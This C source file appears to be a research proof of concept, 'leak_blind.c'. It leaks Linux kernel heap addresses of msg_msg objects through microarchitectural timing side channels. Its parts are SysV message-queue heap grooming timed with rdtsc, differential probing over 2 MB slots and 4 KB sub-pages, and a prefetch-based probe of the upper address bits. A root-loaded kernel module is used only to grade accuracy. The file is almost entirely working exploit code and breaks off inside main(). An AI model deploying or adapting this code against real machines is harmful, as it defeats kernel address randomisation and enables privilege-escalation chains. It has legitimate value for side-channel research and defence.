// leak_blind.c — msg_msg kernel-address leak PoC, **fully BLIND version** (honest end-to-end measurement)
//
// [Difference from the original — why this version exists]
//   The original leak_msg_address.c confirmed MASSAGE success via GT (the
//   `same==32 && msg0 && msg1` check in fill_fresh_page) and retried on
//   failure (the run_massage loop), so it only moved on to LEAK once the
//   page was GT-verified perfect. As a result the reported accuracy is the
//   conditional value
//     P(leak succeeds | GT-verified perfect massage)
//   which is inflated by filtering out massage failures using GT-gating
//   that a real attacker doesn't have. This version removes that
//   gating/retry to measure the true end-to-end rate.
//
// [BLIND principle]
//   - MASSAGE: once a spike (msgsnd timing = SLUBStick, a blind signal)
//     catches a fresh page, fill it with 32 objects and **unconditionally
//     proceed to LEAK without any GT check**. No GT-based retry.
//   - GT is used only for (a) final grading (does the leaked page == the
//     actual msg0 page?), and (b) diagnostic logging (was the massage
//     actually clean?). **GT is never used to decide whether to proceed.**
//   - So if the blind massage was dirty, LEAK still proceeds as-is and is
//     usually graded as a failure → this is exactly the failure the
//     original was hiding, and it's now reflected in the honest success
//     rate.
//
// [Stages]
//  1. MASSAGE(blind): first spike → fill 32 → proceed unconditionally.
//                     clean/dirty is logged only, not gated on.
//  2. LEAK(blind)   : scan slots A/B twice; the intersection of
//                     [(q0-C),(q1-C)] is the msg slot. Scan that slot's 512
//                     4KB sub-pages A/B → the outlier is the msg page.
//  3. DERIVE(C3.2)  : a slab page is page-aligned → object = slab_base + OBJ_SIZE*n.
//  4. VERIFY(grade) : use GT to check whether the leaked page matches the msg0 page.
//
// Build: make   Run: sudo insmod ../leak_4KB_in_2MB_with_gt/gt/msg_gt.ko target_len=64
//                    ./leak_blind <core> <dpm_base_hex> [rounds]

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <sched.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/ipc.h>
#include <sys/msg.h>
#include <x86intrin.h>

#ifndef MSG_COPY
#define MSG_COPY            040000              // non-destructive msgrcv read (doesn't remove the message)
#endif
#ifndef MAP_HUGE_SHIFT
#define MAP_HUGE_SHIFT      26
#endif
#ifndef MAP_HUGE_2MB
#define MAP_HUGE_2MB        (21 << MAP_HUGE_SHIFT)
#endif

#define NUM_2MB_SLOTS       2048                // number of 2MB slots = VA[31:21] (11 bits)
#define NUM_SUBPAGES        512                 // number of 4KB pages per 2MB slot = VA[20:12] (9 bits)
#define SLOT_SIZE           (2UL * 1024 * 1024) // 2 MiB
#define PAGE_SIZE_4KB       4096
#define PROBE_BASE_SLOT     0x100000000UL       // user base for phase1 slot probes
#define PROBE_BASE_SUBPAGE  0x800000000UL       // user base for the phase2 sub-page region
#define DEFAULT_ROUNDS      1500                // rounds per measurement (core3 sweet spot: lower P1_NONE than 1000/3000)
#define MSG_PAYLOAD_SIZE    64                  // sizeof(msg_msg)48+64=112 → msg_msg-128
#define OBJ_SIZE            128                 // msg_msg-128 slab
#define OBJS_PER_PAGE       32                  // msg_msg-128: objs_per_slab=32 (4KB, 1 page)
#define CALIB_SAMPLES       1024                // number of samples for MASSAGE timing calibration
#define MASSAGE_RETRIES     48                  // max retries for MASSAGE spike-guess batches
#define MASSAGE_MAX_SCAN    3000000             // max number of MASSAGE spike-search attempts
#define SPIKE_MULT          3                   // SPIKE_THRESH = median*SPIKE_MULT (verify_massage: buddy new_slab only, ignores partial promotion)
// Fixed band (machine-calibrated values): logs show SUCCESS dt 2725~4260, 4000+ dominated by dirty.
//   A relative band (med×multiplier) drifts upward when med inflates (freq↓),
//   accepting high-dt dirty as MASS_DIRTY.
//   A fixed band unconditionally rejects 4000+, turning frequency-driven dirty
//   into NOSPIKE (retryable).
#define BAND_LO_ABS         2700                // fixed band lower bound
#define BAND_HI_ABS         4000                // fixed band upper bound
#define PRE_FILL_Q          2048                // drain warm partial slabs before massage (1 per queue)
#define MEAS_Q_BUDGET       8000                // max fresh-queue count for spike search (queue-per-message)
#define WARMUP_ROUNDS       150                 // warmup rounds discarded before measuring
#define POSITIVE_THRESHOLD  4.0                 // "positive (collision)" threshold in slot scan (cycles)
#define MAX_CANDIDATES      12                  // max number of candidate slots
#define DUMMY_QUEUES        8192                // number of dummy queues to separate msq0/msq1 (~2MB)
#define SPRAY_COUNT         16384               // number of spray msgs to separate control (~2.6MB)
#define PAGE_BASE_MASK      (~0xFFFUL)          // 4KB page-base mask

struct msg_buf {
    long mtype;
    char mtext[4096];
};

static unsigned        g_rounds;
static struct msg_buf *recv_buf;
static uint64_t       *samples_a, *samples_b;   // latency buffers for A/B differencing
static int             VB = 0;                   // VERBOSE env var → detailed diagnostic logging

// Track every queue id we create (cleaned up with RMID at the end → avoid SysV leaks)
static int *tracked_queues, num_tracked, tracked_cap;

// ── Timing helpers ────────────────────────────────────────────────────────
static inline uint64_t rdtsc_start(void)
{
    unsigned a, d;
    __asm__ __volatile__("lfence\nrdtsc\nlfence" : "=a"(a), "=d"(d) :: "memory");
    return ((uint64_t)d << 32) | a;
}

static inline uint64_t rdtsc_end(void)
{
    unsigned a, d, c;
    __asm__ __volatile__("rdtscp\nlfence" : "=a"(a), "=d"(d), "=c"(c) :: "memory");
    return ((uint64_t)d << 32) | a;
}

static inline uint64_t time_load(volatile char *p)
{
    uint64_t start = rdtsc_start();
    (void)*p;
    return rdtsc_end() - start;
}

static int cmp_u64(const void *a, const void *b)
{
    uint64_t x = *(uint64_t *)a, y = *(uint64_t *)b;
    return (x > y) - (x < y);
}

// ── Queue tracking/cleanup ────────────────────────────────────────────────
static void track_queue(int q)
{
    if (num_tracked >= tracked_cap) {
        tracked_cap = tracked_cap ? tracked_cap * 2 : 512;
        tracked_queues = realloc(tracked_queues, tracked_cap * sizeof(int));
    }
    tracked_queues[num_tracked++] = q;
}

static void cleanup_queues(void)
{
    for (int i = 0; i < num_tracked; i++)
        msgctl(tracked_queues[i], IPC_RMID, NULL);
}

// Read an msg_gt sysfs param (last_addr / last_pagesize / etc) as unsigned long (GT, for grading)
static unsigned long read_gt_param(const char *name)
{
    char path[128];
    snprintf(path, sizeof(path), "/sys/module/msg_gt/parameters/%s", name);
    int fd = open(path, O_RDONLY);
    if (fd < 0)
        return 0;

    char buf[32] = {0};
    if (read(fd, buf, 31) <= 0) {
        close(fd);
        return 0;
    }
    close(fd);
    return strtoul(buf, NULL, 0);
}

// "kernel address of the most recently allocated msg_msg"
static unsigned long read_gt_last_addr(void)
{
    return read_gt_param("last_addr");
}

// last_tier from the slub_tier module (0=FAST freelist, 1=PARTIAL node-partial, 2=FRESH new-page).
//   Must be loaded alongside msg_gt (both hook load_msg via kretprobe, coexistence is fine). -1 if absent.
static int read_tier(void)
{
    int fd = open("/sys/module/slub_tier/parameters/last_tier", O_RDONLY);
    if (fd < 0)
        return -1;
    char buf[16] = {0};
    int r = read(fd, buf, 15);
    close(fd);
    return r > 0 ? (int)strtol(buf, NULL, 0) : -1;
}
static const char *tier_name(int t)
{
    return t == 2 ? "FRESH" : t == 1 ? "PARTIAL" : t == 0 ? "FAST" : "?";
}

// A/B differential measurement: alternate only the trigger between qA/qB on the
//   same probe → latency difference (median).
//   Both sides must use msgrcv so syscall churn cancels out (a no-op baseline
//   doesn't work).
//   delta>0 = qA collides more with the probe (i.e. qA touches the probe's
//   slot/page).
static double measure_diff(volatile char *probe, int qa, int qb)
{
    unsigned na = 0, nb = 0;
    for (unsigned r = 0; r < 2 * (g_rounds + WARMUP_ROUNDS); r++) {
        int use_a = r & 1;                                  // alternate A/B on even/odd (cancels drift)
        (void)*probe; _mm_mfence();                         // PRIME
        msgrcv(use_a ? qa : qb, recv_buf, MSG_PAYLOAD_SIZE, 0, MSG_COPY | IPC_NOWAIT); // TRIGGER
        _mm_mfence();
        uint64_t t = time_load(probe);                      // PROBE
        if (r < 2 * WARMUP_ROUNDS)
            continue;
        if (use_a) samples_a[na++] = t;
        else       samples_b[nb++] = t;
    }
    qsort(samples_a, na, 8, cmp_u64);
    qsort(samples_b, nb, 8, cmp_u64);
    return (double)samples_a[na / 2] - (double)samples_b[nb / 2];
}

// Send 1 msg_msg to the shared pool queue (= allocate 1 kmalloc-128 object) and
//   return the msgsnd cycle count.
//   If the queue is full (msgmnb), moves on to a new queue. Used for SLUBStick
//   timing (slow = new page).
static int pool_queue = -1;
static uint64_t measure_msg_alloc_time(struct msg_buf *msg)
{
    if (pool_queue < 0) {
        pool_queue = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
        track_queue(pool_queue);
    }
    uint64_t start = rdtsc_start();
    int err = msgsnd(pool_queue, msg, MSG_PAYLOAD_SIZE, IPC_NOWAIT); // allocate 1 kmalloc-128 slot
    uint64_t elapsed = rdtsc_end() - start;
    if (!err)
        return elapsed;
    if (errno == EAGAIN) {                                  // queue full → new queue
        pool_queue = -1;
        return measure_msg_alloc_time(msg);
    }
    return 0;
}

static void pin_to_core(int core)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(core, &set);
    if (sched_setaffinity(0, sizeof(set), &set))
        perror("affinity");
}

// Create a new queue and send 1 msg (= allocate a fresh msg_msg-128) and return
//   the msgsnd cycle count.
//   verify_massage style: always a fresh queue → avoids re-occupying an old
//   page via free-list reuse (LIFO).
//   Slow (dt≥thresh) = buddy allocated a new page. Unlike the shared pool
//   queue (measure_msg_alloc_time), there's no queue-overflow boundary noise,
//   so a spike points to a genuine slab boundary.
static uint64_t alloc_fresh_and_time(struct msg_buf *msg)
{
    int q = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
    if (q < 0)
        return 0;
    track_queue(q);
    uint64_t start = rdtsc_start();
    msgsnd(q, msg, MSG_PAYLOAD_SIZE, 0);
    return rdtsc_end() - start;
}

// ── MASSAGE ────────────────────────────────────────────────────────────────

// Derive the fresh new_slab spike threshold from the msgsnd time distribution.
//   Use the "largest gap" between the fast cluster and the spike cluster as
//   the threshold (robust to median drift).
//   Excludes the extreme tail (>p98) from the scan — so a giant outlier
//   doesn't inflate the threshold.
static uint64_t calibrate_spike_threshold(struct msg_buf *msg)
{
    // verify_massage style: median*SPIKE_MULT from the 1-alloc-per-fresh-queue
    //   timing distribution.
    //   Only a fresh page (buddy new_slab) is slow → spike. Node-partial
    //   promotion (~1500cyc) falls below median×3 and gets filtered out.
    //   median+40 gives a safe minimum margin.
    uint64_t *samples = malloc(CALIB_SAMPLES * sizeof(uint64_t));
    for (int i = 0; i < CALIB_SAMPLES; i++) {
        uint64_t t = alloc_fresh_and_time(msg);
        samples[i] = t ? t : 1;
    }
    qsort(samples, CALIB_SAMPLES, 8, cmp_u64);

    uint64_t median = samples[CALIB_SAMPLES / 2];
    uint64_t p90 = samples[CALIB_SAMPLES * 90 / 100];
    uint64_t p99 = samples[CALIB_SAMPLES * 99 / 100];
    free(samples);

    if (VB) fprintf(stderr, "massage: calib med=%lu p90=%lu p99=%lu → fixed band=[%d..%d]\n",
            (unsigned long)median, (unsigned long)p90, (unsigned long)p99,
            BAND_LO_ABS, BAND_HI_ABS);
    return median;   // the caller computes the band as med×[LO..HI]
}

// Fill the fresh page right after a spike with our 32 msg_msg objects —
//   **BLIND: proceeds unconditionally.**
//   slot0=spike alloc, slot1=msg0(q0), slot2=msg1(q1), slot3..31=pool filler.
//   Unlike the original, this does NOT gate on a "all 32 on the same page" GT
//   check. It fills all 32, records msg0_addr (for grading), and always
//   returns 1. The GT read here (addrs[]) is used only for diagnostics
//   (clean/dirty logging) and as the grading criterion (msg0_addr) — never to
//   decide whether to proceed.
static int fill_fresh_page_blind(struct msg_buf *msg, int q0, int q1, unsigned long spike_addr,
                                 uint64_t spike_dt, int spike_tier,
                                 unsigned long *msg0_addr, unsigned long *msg0_pagesize)
{
    unsigned long addrs[OBJS_PER_PAGE];

    addrs[0] = spike_addr;                              // slot0 = spike alloc (pool)
    msgsnd(q0, msg, MSG_PAYLOAD_SIZE, 0);
    addrs[1] = read_gt_last_addr();                     // msg0 (GT: grading criterion)
    unsigned long ps0 = read_gt_param("last_pagesize"); // msg0 mapping size
    msgsnd(q1, msg, MSG_PAYLOAD_SIZE, 0);
    addrs[2] = read_gt_last_addr();                     // msg1
    for (int n = 3; n < OBJS_PER_PAGE; n++) {           // 29 fillers (fresh queue: avoids LIFO reuse)
        int fq = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
        if (fq >= 0) {
            track_queue(fq);
            msgsnd(fq, msg, MSG_PAYLOAD_SIZE, 0);
        }
        addrs[n] = read_gt_last_addr();
    }

    // Grading criterion: unconditionally record the msg0 address and proceed (not a gate)
    *msg0_addr = addrs[1];
    *msg0_pagesize = ps0;

    // DIAGNOSTIC ONLY: was the blind massage actually clean? (doesn't affect whether we proceed)
    unsigned long base = addrs[1] & PAGE_BASE_MASK;     // msg0's page as the reference
    int same = 0;
    for (int k = 0; k < OBJS_PER_PAGE; k++)
        if (addrs[k] && (addrs[k] & PAGE_BASE_MASK) == base)
            same++;
    int m1 = (addrs[2] & PAGE_BASE_MASK) == base;
    int clean = (same == OBJS_PER_PAGE && m1);
    if (VB)
        fprintf(stderr, "massage-blind: clean=%d spike_tier=%s(%d) dt=%lu base=0x%012lx same=%d/%d m1=%d pagesize=%luKB (proceeding)\n",
                clean, tier_name(spike_tier), spike_tier, (unsigned long)spike_dt,
                base >> 12, same, OBJS_PER_PAGE, m1, ps0 >> 10);
    else
        fprintf(stderr, "massage-blind: clean=%d pagesize=%luKB\n", clean, ps0 >> 10);
    return 1;                                           // always proceeds
}

// Whether dt falls within the clean-page band-pass (clean is low dt: med×[3.4..4.7], dirty is med×5+).
static int in_clean_band(uint64_t dt, uint64_t band_lo, uint64_t band_hi)
{
    return dt >= band_lo && dt <= band_hi;
}

// BLIND massage (band-pass): catches and fills the first spike whose dt falls
//   in the clean band [med×3..med×4.5].
//   Clean has lower dt than dirty (fresh-page PCP allocation). No
//   GT-gating/retry.
static int run_massage_blind(struct msg_buf *msg, int q0, int q1, uint64_t median,
                             unsigned long *msg0_addr, unsigned long *msg0_pagesize)
{
    uint64_t band_lo = BAND_LO_ABS;   // fixed band (independent of med)
    uint64_t band_hi = BAND_HI_ABS;
    (void)median;                     // median is only for diagnostic output

    // PRE_FILL: drain warm partial slabs → so the next spike is a genuine fresh 32-slot slab.
    for (int i = 0; i < PRE_FILL_Q; i++) {
        int q = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
        if (q < 0)
            break;
        track_queue(q);
        msgsnd(q, msg, MSG_PAYLOAD_SIZE, 0);
    }

    long idx = 0;
    while (idx < MEAS_Q_BUDGET) {
        uint64_t dt = alloc_fresh_and_time(msg);            // 1 per fresh queue (avoids LIFO reuse)
        idx++;

        if (!in_clean_band(dt, band_lo, band_hi))           // band-pass: only accept the clean band
            continue;

        unsigned long spike_addr = read_gt_last_addr();     // GT: for diagnostic base (slot0)
        int spike_tier = read_tier();                       // TIER-EXP: spike's SLUB tier (captured before fills)

        fill_fresh_page_blind(msg, q0, q1, spike_addr, dt, spike_tier, msg0_addr, msg0_pagesize);
        return 1;                                           // proceed immediately on the first spike
    }
    fprintf(stderr, "massage-blind: FAIL — never found a spike (idx=%ld)\n", idx);
    return 0;
}

// ── LEAK ────────────────────────────────────────────────────────────────────

// Control victim queue: push the frontier forward via spray to put msgC on a
//   different slot, and return the queue id.
//   msgC is the reference B for the A/B differential. It must be on a
//   different slot from msg0, or the msg signal cancels out in the
//   differential.
//   Fills *control_addr with msgC's kernel address (diagnostic only — if it's
//   on the same slot as msg0 the differential cancels out).
static int setup_control_queue(struct msg_buf *msg, unsigned long *control_addr)
{
    for (long i = 0; i < SPRAY_COUNT; i++)
        measure_msg_alloc_time(msg);
    int q = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
    track_queue(q);
    msgsnd(q, msg, MSG_PAYLOAD_SIZE, 0);
    *control_addr = read_gt_last_addr();
    return q;
}

// Maps a single slot (VA[31:21]==slot) as a probe + faults it in. Returns NULL on failure.
//   use_2mb=0: 4KB probe (strong signal +10 for the common 2MB-target case, fast path).
//   use_2mb=1: 2MB hugepage probe (signal for both 2MB/4KB targets, fallback). Per
//              bit_sweep, a 4KB probe is blind to a 4KB target (4KB-4KB=0), so it's
//              only rescanned with 2MB in that case.
//   Hugepages may run out → reuse per-slot map→measure→unmap.
static volatile char *map_slot_probe(unsigned slot, int use_2mb)
{
    uintptr_t addr = PROBE_BASE_SLOT | ((uintptr_t)slot << 21);
    int flags = MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE;
    if (use_2mb)
        flags |= MAP_HUGETLB | MAP_HUGE_2MB;
    void *m = mmap((void *)addr, use_2mb ? SLOT_SIZE : PAGE_SIZE_4KB,
                   PROT_READ | PROT_WRITE, flags, -1, 0);
    if (m == MAP_FAILED)
        return NULL;
    *(volatile char *)addr = 1;                             // fault-in
    return (volatile char *)addr;
}

// phase1: scan every slot at the given probe size, filling d0/d1. Returns the number of slots skipped.
static int phase1_scan(int q0, int q1, int qC, int use_2mb, double *d0, double *d1)
{
    size_t len = use_2mb ? SLOT_SIZE : PAGE_SIZE_4KB;
    int n_skip = 0;
    for (unsigned v = 0; v < NUM_2MB_SLOTS; v++) {
        volatile char *probe = map_slot_probe(v, use_2mb);
        if (!probe) {                                       // mapping failed → skip
            d0[v] = d1[v] = 0.0;
            n_skip++;
            continue;
        }
        d0[v] = measure_diff(probe, q0, qC);                // (msg0 - msgC)
        d1[v] = measure_diff(probe, q1, qC);                // (msg1 - msgC)
        munmap((void *)probe, len);
    }
    return n_skip;
}

// Candidate score = min(d0,d1) (must collide in both scans to be the msg slot). Used to sort by descending delta.
struct cand_score { int slot; double score; };
static int cmp_cand_desc(const void *a, const void *b)
{
    double x = ((const struct cand_score *)a)->score;
    double y = ((const struct cand_score *)b)->score;
    return (x < y) - (x > y);                               // descending
}

// Among slots exceeding the threshold in both scans, take the top MAX_CANDIDATES by score.
//   (Previously took the first K starting from v=0 → a bug where low-slot noise
//   pushed out the real GT. Now top-K.)
//   msq0-only (d0) / msq1-only (d1) noise is dropped by min(); common noise is
//   already zeroed by the qC differential.
static int find_candidates(const double *d0, const double *d1, int *candidate_slots)
{
    struct cand_score *all = malloc(NUM_2MB_SLOTS * sizeof(*all));
    int m = 0;
    for (unsigned v = 0; v < NUM_2MB_SLOTS; v++) {
        if (d0[v] >= POSITIVE_THRESHOLD && d1[v] >= POSITIVE_THRESHOLD) {
            all[m].slot = (int)v;
            all[m].score = d0[v] < d1[v] ? d0[v] : d1[v];   // the weaker side
            m++;
        }
    }
    qsort(all, m, sizeof(*all), cmp_cand_desc);
    int n = m < MAX_CANDIDATES ? m : MAX_CANDIDATES;
    for (int i = 0; i < n; i++)
        candidate_slots[i] = all[i].slot;
    free(all);
    return n;
}

// Scan a candidate slot's 512 4KB sub-pages A/B → the min outlier is the msg page (VA[20:12]).
//   Only the 4KB page where msg actually lives matches VA[20:12] all the way →
//   predictor warming minimizes latency there.
//   -1 on mapping failure.
static int cmp_double(const void *a, const void *b)
{
    double x = *(const double *)a, y = *(const double *)b;
    return (x > y) - (x < y);
}

// Scan a candidate slot's 512 4KB sub-pages A/B → return the msg page (VA[20:12]).
//   The match is the outlier furthest from the bulk (median):
//     2MB target → everything collides (~10), only the match is low → bottom outlier (argmin)
//     4KB/1GB target → mostly no collision (~0), only the match spikes → top outlier (argmax)
//   Picking max |delta − median| handles both polarities automatically. -1 on mapping failure.
static int locate_subpage(unsigned slot, int q0, int qC, double *prof)
{
    uintptr_t region = PROBE_BASE_SUBPAGE | ((uintptr_t)slot << 21);
    void *m = mmap((void *)region, SLOT_SIZE, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE, -1, 0);
    if (m == MAP_FAILED) {
        perror("mmap2");
        return -1;
    }
    for (unsigned s = 0; s < NUM_SUBPAGES; s++)
        *((volatile char *)region + (size_t)s * PAGE_SIZE_4KB) = 1; // fault in all 512 pages

    // Accumulate over R sweeps → the sub-cycle dip emerges above integer-median noise.
    //   Must be structured as outer=repeat / inner=subpage so per-sweep drift cancels out.
    #define P2_REPS 4
    double d[NUM_SUBPAGES] = {0}, sorted[NUM_SUBPAGES];
    for (int r = 0; r < P2_REPS; r++)
        for (unsigned s = 0; s < NUM_SUBPAGES; s++)
            d[s] += measure_diff((volatile char *)region + (size_t)s * PAGE_SIZE_4KB, q0, qC);
    if (prof)
        for (unsigned s = 0; s < NUM_SUBPAGES; s++) prof[s] = d[s];  // diagnostics (sum)
    munmap((void *)region, SLOT_SIZE);

    memcpy(sorted, d, sizeof(sorted));
    qsort(sorted, NUM_SUBPAGES, sizeof(double), cmp_double);
    double median = sorted[NUM_SUBPAGES / 2];

    int best = 0;
    double best_dev = -1.0;
    for (unsigned s = 0; s < NUM_SUBPAGES; s++) {
        double dev = d[s] - median;
        if (dev < 0)
            dev = -dev;
        if (dev > best_dev) {
            best_dev = dev;
            best = (int)s;
        }
    }
    return best;
}

// ── DERIVE(C3.2) + VERIFY ───────────────────────────────────────────────────
static void report_results(int num_candidates, const int *candidate_slots, const int *candidate_subpages,
                           const double *d0, const double *d1, unsigned long dpm_base,
                           unsigned long msg0_addr, unsigned long control_addr, unsigned long msg0_pagesize)
{
    unsigned gt_slot = (unsigned)((msg0_addr >> 21) & 0x7FF);
    unsigned gt_subpage = (unsigned)((msg0_addr >> 12) & 0x1FF);
    unsigned ctl_slot = (unsigned)((control_addr >> 21) & 0x7FF);  // msgC's slot
    int ctl_aliases = (ctl_slot == gt_slot);                       // is qC on the same slot as msg? → cancels the differential

    // Diagnostic: distinguish failure modes — (a) zero candidates / (b) GT slot missing or misselected / (c) sub misselected
    int gt_idx = -1;
    for (int c = 0; c < num_candidates; c++)
        if (candidate_slots[c] == (int)gt_slot)
            gt_idx = c;
    fprintf(stderr, "leak-dbg: ncand=%d gt=(0x%03x,0x%03x) pgsz=%luKB d0[gt]=%.1f d1[gt]=%.1f ctl_slot=0x%03x%s cands=[",
            num_candidates, gt_slot, gt_subpage, msg0_pagesize >> 10, d0[gt_slot], d1[gt_slot],
            ctl_slot, ctl_aliases ? "(ALIAS!)" : "");
    for (int c = 0; c < num_candidates; c++)
        fprintf(stderr, "%s0x%03x", c ? "," : "", candidate_slots[c]);
    if (gt_idx >= 0)
        fprintf(stderr, "] gt_in_cand sub=0x%03x%s\n",
                candidate_subpages[gt_idx], candidate_subpages[gt_idx] == (int)gt_subpage ? "=OK" : "!=gt(c)");
    else
        fprintf(stderr, "] gt_NOT_in_cand(b)\n");

    if (!VB) return;   // below is human-facing diagnostics (page leak, etc.) — not used by the bench
    int hit = -1;
    for (int c = 0; c < num_candidates; c++) {
        unsigned page_number = (candidate_slots[c] << 9) | candidate_subpages[c]; // leaked VA[31:12]
        uintptr_t slab_base = (dpm_base & ~0xFFFFFFFFUL) |  // VA[31:12] is exact, upper bits are assumed
                              ((uintptr_t)candidate_slots[c] << 21) |
                              ((uintptr_t)candidate_subpages[c] << 12);
        int match = (candidate_slots[c] == (int)gt_slot && candidate_subpages[c] == (int)gt_subpage);
        printf("  page%d: VA[31:12]=0x%05x slab_base=0x%012lx (objs = base+%d*n, n<%d)%s\n",
               c, page_number, slab_base, OBJ_SIZE, OBJS_PER_PAGE, match ? "  <== msg page" : "");
        if (match) hit = c;
    }

    printf("GT msg0 = 0x%016lx  page VA[31:12]=0x%05lx  off 0x%03lx\n",
           msg0_addr, (msg0_addr >> 12) & 0xFFFFF, msg0_addr & 0xFFF);
    if (hit < 0) {
        printf("=> FAIL: msg page not leaked\n");
        return;
    }
    unsigned long off = msg0_addr & 0xFFF;                  // msg0's byte offset within its page
    int on_page = (off % OBJ_SIZE == 0) && off < 4096;      // a multiple of OBJ_SIZE means slab-aligned
    printf("=> page leak %s ; msg0 at offset 0x%03lx = obj %lu  -> msg0 IS slab_base+%d*%lu %s\n",
           num_candidates == 1 ? "UNIQUE" : "(multi-candidate)", off, off / OBJ_SIZE, OBJ_SIZE, off / OBJ_SIZE,
           on_page ? "✓" : "(off not slab-aligned?!)");
}

// ── BAND LEAK (upper bits VA[35:32]) ────────────────────────────────────────
//   For the VA[31:12] (lo) given by way-pred, distinguish among 16 band
//   candidates using a THP 2MB eviction-set + msgrcv(target queue) trigger +
//   prefetcht0 hit/miss. Only the correct band has a low median.
#include <sys/mman.h>
#define DMAP_BASE   0xffff888000000000UL
#define BAND_GB4    0x100000000UL
#define BAND_NEV    24
#define BAND_STEP   (1UL << 28)          // 256MB: keeps VA[27:21] fixed while distinguishing pages
#ifndef MADV_HUGEPAGE
#define MADV_HUGEPAGE 14
#endif

static int leak_band(int qtrig, unsigned long lo)   // lo = VA[31:12] (page-aligned low32)
{
    static char *ev[BAND_NEV];
    unsigned set = (unsigned)((lo >> 21) & 0x7f);    // object's 2MB TLB set (shared by L1/L2)
    unsigned long eb = 0x10000000000UL | ((unsigned long)set << 21);
    for (int i = 0; i < BAND_NEV; i++) {             // THP anonymous 2MB evict-set (unprivileged)
        void *p = mmap((void *)(eb + (unsigned long)i * BAND_STEP), 1 << 21,
                       PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE, -1, 0);
        if (p == MAP_FAILED) { fprintf(stderr, "band: THP mmap fail @%d\n", i); return -1; }
        madvise(p, 1 << 21, MADV_HUGEPAGE);
        memset(p, 1, 1 << 21);                       // touch → secure a 2MB THP page
        ev[i] = p;
    }
    int N = 2000;
    uint64_t *buf = malloc((size_t)N * 8);
    struct msg_buf rb;
    int best = -1; uint64_t bm = ~0UL;
    for (int b = 0; b < 16; b++) {
        uintptr_t c = DMAP_BASE + (uint64_t)b * BAND_GB4 + lo;
        for (int i = 0; i < N; i++) {
            for (int j = 0; j < BAND_NEV; j++) (void)*(volatile char *)ev[j];   // EVICT 2MB set
            _mm_mfence();
            msgrcv(qtrig, &rb, MSG_PAYLOAD_SIZE, 0, MSG_COPY | IPC_NOWAIT);      // TRIGGER (obj access)
            uint64_t s, e;
            _mm_mfence(); _mm_lfence(); s = __rdtsc(); _mm_lfence();
            asm volatile("prefetcht0 (%0)" :: "r"(c) : "memory");               // MEASURE
            _mm_lfence(); e = __rdtsc();
            buf[i] = e - s;
        }
        qsort(buf, N, 8, cmp_u64);
        uint64_t md = buf[N / 2];
        if (md < bm) { bm = md; best = b; }
    }
    for (int i = 0; i < BAND_NEV; i++) munmap(ev[i], 1 << 21);
    free(buf);
    return best;
}

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "Usage: %s <core> <dpm_base_hex> [rounds]\n", argv[0]);
        return 1;
    }

    VB = (getenv("VERBOSE") != NULL);      // VERBOSE=1 ./leak_fulladdr ... → detailed logging
    int core = atoi(argv[1]);
    pin_to_core(core);

    unsigned long dpm_base = strtoul(argv[2], NULL, 0);     // for VA[47:32] labeling only (assumed value; unused by the leak)
    g_rounds = (argc >= 4) ? (unsigned)strtoul(argv[3], NULL, 0) : DEFAULT_ROUNDS;

    struct msg_buf msg;
    msg.mtype = 1;
    memset(msg.mtext, 0x41, MSG_PAYLOAD_SIZE);

    // Create queues: q0, [dummy], q1.
    //   Interleaving dummies between q0/q1 separates msq0/msq1 (msg_queue cache) onto different slots.
    int q0 = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
    track_queue(q0);
    for (int i = 0; i < DUMMY_QUEUES; i++) {
        int q = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
        if (q < 0)
            break;
        track_queue(q);
    }
    int q1 = msgget(IPC_PRIVATE, 0666 | IPC_CREAT);
    track_queue(q1);

    uint64_t median = calibrate_spike_threshold(&msg);

    unsigned long msg0_addr = 0, msg0_pagesize = 0;
    if (!run_massage_blind(&msg, q0, q1, median, &msg0_addr, &msg0_pagesize)) {
        cleanup_queues();
        return 1;
    }

    unsigned long control_addr = 0;
    int qC = setup_control_queue(&msg, &control_addr);

    recv_buf = malloc(sizeof(*recv_buf));
    samples_a = malloc(g_rounds * 8);
    samples_b = malloc(g_rounds * 8);

    // ── LEAK phase1: dual-probe ──
    //   (1) 4KB probe first — strong signal (+10) and good SNR for the common 2MB-target case.
    //   (2) fall back to a 2MB probe if there are zero candidates — a 4KB probe
    //       is blind to a 4KB/1GB target (bit_sweep 4KB-4KB=0), so those are
    //       only caught with 2MB.
    double *d0 = malloc(NUM_2MB_SLOTS * sizeof(*d0));
    double *d1 = malloc(NUM_2MB_SLOTS * sizeof(*d1));
    int candidate_slots[MAX_CANDIDATES];

    phase1_scan(q0, q1, qC, 0, d0, d1);
    int num_candidates = find_candidates(d0, d1, candidate_slots);

    if (num_candidates == 0) {
        int n_skip = phase1_scan(q0, q1, qC, 1, d0, d1);
        if (n_skip && VB)
            fprintf(stderr, "leak: phase1(2MB) skipped %d/%d slots (hugepage map fail)\n",
                    n_skip, NUM_2MB_SLOTS);
        num_candidates = find_candidates(d0, d1, candidate_slots);
    }

    // ── LEAK phase2: 4KB sub-page argmin for each candidate slot ──
    int candidate_subpages[MAX_CANDIDATES];
    double *prof = malloc(NUM_SUBPAGES * sizeof(*prof));
    unsigned gt_slot_d = (unsigned)((msg0_addr >> 21) & 0x7FF);
    unsigned gt_sub_d  = (unsigned)((msg0_addr >> 12) & 0x1FF);

    for (int c = 0; c < num_candidates; c++) {
        int sub = locate_subpage(candidate_slots[c], q0, qC, prof);
        if (sub < 0) {
            cleanup_queues();
            return 1;
        }
        candidate_subpages[c] = sub;
        // Diagnostics (VERBOSE): for the GT slot, compare sub-page selection criteria (|dev| max vs argmin vs argmax)
        if (VB && candidate_slots[c] == (int)gt_slot_d) {
            double srt[NUM_SUBPAGES]; memcpy(srt, prof, sizeof(srt));
